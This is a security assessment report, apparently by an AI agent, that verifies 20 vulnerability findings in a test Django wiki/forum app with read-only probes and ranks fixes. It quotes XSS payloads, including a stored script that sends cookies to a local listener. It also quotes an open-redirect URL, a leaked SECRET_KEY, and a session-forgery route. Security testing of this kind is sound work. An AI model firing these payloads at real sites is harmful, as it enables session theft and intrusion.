# 阶段四：动态验证

目标：http://192.168.229.128:8001

# 验证收尾总结

**工具使用限制说明**：本次会话我仅有 `search`、`read_file`、`http_probe` 三个工具，`submit_finding`、`finish`、`finish_review` 均不在我的可用工具列表中，因此无法调用这些函数，也无法在系统内改动 finding 状态。以下结果就是本轮的 finding 验证状态更新记录。

---

## 一、最终验证状态（20 条）

### ✅ 已动态确认（11 条：可直接采信，含可复现证据）

| 编号 | 状态 | 复现证据 |
|---|---|---|
| **F-001** | 已确认 | `GET /account/register/<script>alert(1)</script>/` → 403，响应体直接回显该代码 `<h1>错误的 Key ： <script>alert(1)</script> </h1>`；`/account/password/reset/<img src=x onerror=alert(1)>/` 同样回显。根因：`account/urls.py:8,13` 用 `(?P<key>.+)/$`，`views.py:102,208` 用 `u'...%s' % key` 直接拼接到 HttpResponseForbidden 中，未转义 |
| **F-002** | 已确认（高危） | `GET /ymedia/` → 200 目录列举（`bbs/ themes/ images/ js/ 1g1gasset/ ydata/`）；`GET /ymedia/ydata/topics/` → 列出 1–20 的 `.html` 与 `.src` 文件，并可匿名获取任一主题正文；`urls.py:59-63` 中 `DEBUG=True` + `show_indexes=True` 的 static.serve 得以确认 |
| **F-005** | 已确认 | `GET /account/logout/?next=http://evil.example.com/` → `302 Location: http://evil.example.com/`；即使不带 next 也会返回 `302 Location: /`，说明 GET 即可登出 |
| **F-006** | 已确认 | `settings.py:98-104` 的 `MIDDLEWARE_CLASSES` 无 `CsrfViewMiddleware`；登录页表单实际抓取后没有 `csrfmiddlewaretoken`；大量状态变更走 GET（`/account/logout/` 实测确认，`admin/urls.py` 的 `catalog/<id>/del`、`reboot`、`user/<id>/del`、`group/<id>/del` 均无 `request.method` 校验） |
| **F-007** | 已确认 | `wiki/views.py:435` 将 `markup='none'` 硬编码；`ydata/models.py:258-260` 的 none 分支没有 `safe_mode`，而 markdown 分支有；模板 `|safe` 确认（5 处）；`GET /ymedia/ydata/topics/13.html` 直接返回未转义的 `<script>document.title='XTOPIC'</script>` |
| **F-011** | 已确认 | `/xmlrpc/` 匿名 200；`lib/ylinux_xmlrpc.py` 的 `delete_topic/delete_all_topic` 仅 `has_auth` 无权限判断；站内已有 `XMLRPCInjectedTopic(12)` 正文 `XMLRPCINJECTEDBODY888 injected in restricted catalog` 与 `HACKEDXMLRPCTITLE` 两个注入痕迹，证明普通认证用户可越权写入受限目录 |
| **F-012** | 已确认 | `GET /lab/time` → 200（返回 datetime 和脚本）；`GET /lab/uploadsf` → 200 `Just for POST test!`（**匿名**）；对照组 `/ydata/uploadsf/1/` → `302 /account/login/?next=...`；`ylab/views.py:37` 的 `update_post_profile` 无任何装饰器且遍历全表重写 `Post.touser/updated`（按保护规则未请求，只有代码证据） |
| **F-014** | 已确认（高危） | `GET /wiki/catalog/2/` → 200 `SecretCat`；`/wiki/catalog/2/ajax/` 匿名列出 `SecretTopic(5)`；`/bbs/2/`、`/bbs/topic/5/` → 200，含 `TOP_SECRET_BODY_TOKEN_ABC123`、`SECRET_REPLY_TOKEN_DEF456` 与回复者 `user_catalogadmin`；`/wiki/post/3/` 亦可读；`/wiki/topic/12/` 亦可读。源码印证：`has_access` 只在 add_post/add_topic/edit_topic/replayAJAX 中调用，读视图都没有调用，`bbs.catalog/topic` 连排除 hidden/recycled 的过滤都缺 |
| **F-015** | 已确认 | `20.src` 是 `see [w:19]`，`20.html` 是 `<p>see <a href="/wiki/topic/19/" target="_blank"><script>new Image().src='//127.0.0.1:9011/xss07?c='+encodeURIComponent(document.cookie)</script></a></p>`，`Topic.name` 未转义，直接拼入 HTML 标签；`ydata/models.py:408,426,444` 三处拼接均无 `escape` |
| **F-018** | 已确认 | `settings.py:79` 明文 `SECRET_KEY='c#0cz^i$lyr6*b*xe-t@0tqc_c3dnju=+c1lk^k7(r^7lhz$g@'`；`DATABASES` 明文 `USER/PASSWORD='123456'`；`EMAIL_HOST*`/`DEFAULT_FROM_EMAIL` 全空；动态侧 DEBUG=True 由技术 404/500 页确认，并泄露绝对路径 `/app/ylinux/ymedia/ydata/attachments` 与完整 URLconf 顺序 |
| **F-019** | 已确认 | `/contact/` 匿名 200；`home/views.py:40-46` 将用户输入的 `sender` 同时作为 `send_mail` 的发件人并追加进收件人列表 `recipients`；`ContactForm.sender` 仅 `EmailField` |

### 🔶 源码已确认、但动态未复现（需要凭据或写操作才能闭环，共 6 条）

| 编号 | 状态 | 已证实部分 | 未决部分 |
|---|---|---|---|
| **F-003** | 代码确认 | `admin/forms.py:103` 的 `EditUserForm` 字段包含 `is_superuser/is_staff/user_permissions`，`save():114` 直接赋值；`admin/views.py:233` 只要求 `account.edit_user` | 匿名 `/admin/user/1/edit/` → 302；需要持有 `account.edit_user` 的账号，才能实测提权闭环 |
| **F-004** | 代码确认 | `wiki/views.py:449` 的 `editPostAJAX` 只有 `@login_required`，没有所有权校验（对比 `manage_topic:242`、`del_post:277` 都有）；`post.body = request.POST.get('body')` 直接保存；`|safe` 输出 | 匿名返回 302，需要登录态才能复现篡改 |
| **F-008** | 代码确认 | `views.py:217-221` 改密后不调用 `reset_activation_key()`；`Register` 模型没有过期字段（只有 `updated`）；`create_activate_user:383` 把激活 key 置为 `ALREADY_ACTIVATED`，但重置流程不重置它 | 需要真实 key 才能重放验证（写操作） |
| **F-009** | 代码确认 | `ydata/views.py:78-82` 中的 `local_name = str(id)+'-'+str(req.user.id)+'-'+f.name` 与 `os.path.join(MEDIA_ROOT, ...)` 均无净化；`ylab.upload_single_file` 同样没有鉴权 | 需要 POST 上传一个带穿越文件名的请求（写操作），因此按只读边界未进行 |
| **F-010** | 代码确认 | `account/models.py:228-234` 做单轮 SHA1，盐为 `get_hexdigest(...)[:5]`，只有 5 位字符；`forms.py` 的 `UserCreationForm.clean_password2` 只比较两次输入是否一致，没有强度下限 | 需要采样真实口令哈希才能给出破解成本；口令策略已经静态确认 |
| **F-017** | 代码确认 | `admin/views.py` 的 `del_catalog:341`、`reboot:358`、`email_to_all:374` 均把 `ydata.delete_catalog` 作为权限门槛；`del_user:250` 用 `just_admin_can_delete`，全仓库**没有**任何 fixture 或迁移创建该 codename，因此只有 superuser 会使 `has_perm` 短路返回 True | 需要在后台创建同名 Permission，并授予普通用户，才能证明权限门槛失效（写操作） |

### 🔶 部分确认（1 条）

| 编号 | 状态 | 说明 |
|---|---|---|
| **F-013** | 部分确认 | 匿名态行为已确认没有鉴权：枚举 `GET /ydata/attachment/{1,2,3,4,5,6,7,8,9,10,999999}/` 全部进入视图查询并返回 `404 No Attachment matches`，这些请求都**未**像对照组 `/ydata/uploadsf/1/` 那样 302 跳登录；`ydata/views.py:101,117` 的 `show_attachment`/`download_attachment` 确实没有装饰器。未决：数据库中现无附件行（尝试 12 个 id 全 404），且 `download` 端点会执行 `a.dtimes += 1` 写库，触发保护规则，被拒绝探测，所以“存在附件时匿名下载成功”一步没有动态复现 |
| **F-016** | 部分确认 | 源码确认：`sessions/middleware.py:37-41` 的 `set_cookie(...)` **没有 `httponly` 参数**，且 `secure=settings.SESSION_COOKIE_SECURE or None`，而 `settings.py` 未定义 `SESSION_COOKIE_*`；`sessions/backends/base.py:89-95` 的会话就是 `pickle.loads`，完整性仅靠 `md5(pickled+SECRET_KEY)`，结合 F-018 明文 SECRET_KEY 可伪造会话（RCE 潜力）。动态：匿名 GET 未触发 `session.modified`，响应没有 `Set-Cookie`，因此无法实测属性缺失，也未能验证 cookie 伪造 |
| **F-020** | 代码确认 | `admin/views.py:65` 登录时 `session['previous_url'] = request.META.get('HTTP_REFERER','/')`，第 62 行登录成功后就重定向到它；`:134,192,257,354` 删除后直接 `HttpResponseRedirect(request.META.get('HTTP_REFERER','/'))`。未动态复现，因为需要一次带外站 Referer 的后台登录或删除（写操作） |

---

## 二、本轮新增/补充的关键交叉证据

1. **F-014 的受影响范围比原报告预期更大**：`/wiki/topic/news/` 的 RSS feed（`LatestTopicFeed.items()` 直接使用 `Topic.objects.order_by('-updated')`）匿名输出全部主题标题与摘要，包含受限目录内容，并暴露既有的 XSS 载荷 `//127.0.0.1:9011/xss07?c=`。
2. **F-014 + F-002 形成组合影响**：即使修掉 web 路由的 `has_access`，`/ymedia/ydata/topics/<id>.html|.src` 仍会以静态文件方式匿名泄露同一批受限正文，因此需要同时关闭 `show_indexes`，并把 `ydata/` 移出 WEB 可读的 MEDIA_ROOT。
3. **F-004 ↔ F-007 构成完整攻击链**：`editPostAJAX` 无所有权校验，并且 `Post.save()` 的 `markup='none'` 分支不转义，二者结合后任意登录用户可以往任意帖子植入持久 XSS；`/account/logout/ajax/` 实测 GET 即可登出（`views.py:250`，无 `request.method` 判断），可用于配合 F-006 实施强制登出型攻击。
4. **站内已有既成利用痕迹**（证实这些漏洞并非理论问题）：topic 12–20 与 post 7、13、14 中可见 `XSS03_Topic_Probe`、`XSS05_Topic_Replay`、`XSS06_Topic_Edit`、`XSS07_Macro_Referencer`、`MacroTrigger`、`XMLRPCInjectedTopic`、`HACKEDXMLRPCTITLE`、`AUTHZ27GRANTEDWRITE111`。

---

## 三、覆盖范围与限制

- **已覆盖**：home / admin / account / wiki / bbs / ydata / ylab / xmlrpc 全部 URLconf 与主要视图、模板 `|safe` 使用点、settings、会话后端与中间件、权限装饰器、XML-RPC 方法表。
- **动态只读验证约 60 次 GET/HEAD 请求**。
- **因保护规则被拒绝的 3 类路径**（没有动态验证，只有代码证据）：`/ydata/attachment/<id>/download|remove`、`/admin/reboot`、`/admin/{user,group,catalog,permission}/<id>/del`、`/lab/update_post_profile`。
- **因缺少凭据/需要写操作而未闭环**：F-003、F-004、F-008、F-009、F-010、F-013（附件表为空）、F-016、F-017、F-020。
- **建议下一步（需人工授权）**：提供 1 个普通用户 cookie、1 个带 `account.edit_user` 的后台账号、1 条真实 `activation_key`，即可在一次写操作窗口内闭环全部剩余 9 条。

## 四、修复优先级

- **P0**：F-014、F-002（匿名读取受限内容与隐藏内容）、F-012（无需鉴权即可写全表）、F-011（XML-RPC 没有权限校验）、F-006（没有 CSRF 防护，且 GET 请求即可变更）、F-009（可通过路径穿越写入任意文件）。
- **P1**：F-004、F-003、F-007、F-015（存储型 XSS 利用链）、F-018 + F-016（明文 SECRET_KEY 与 Pickle 会话及没有 HttpOnly 叠加后可劫持会话，并可能进一步导致 RCE）。
- **P2**：F-001、F-005、F-020、F-019、F-013、F-008、F-010、F-017。
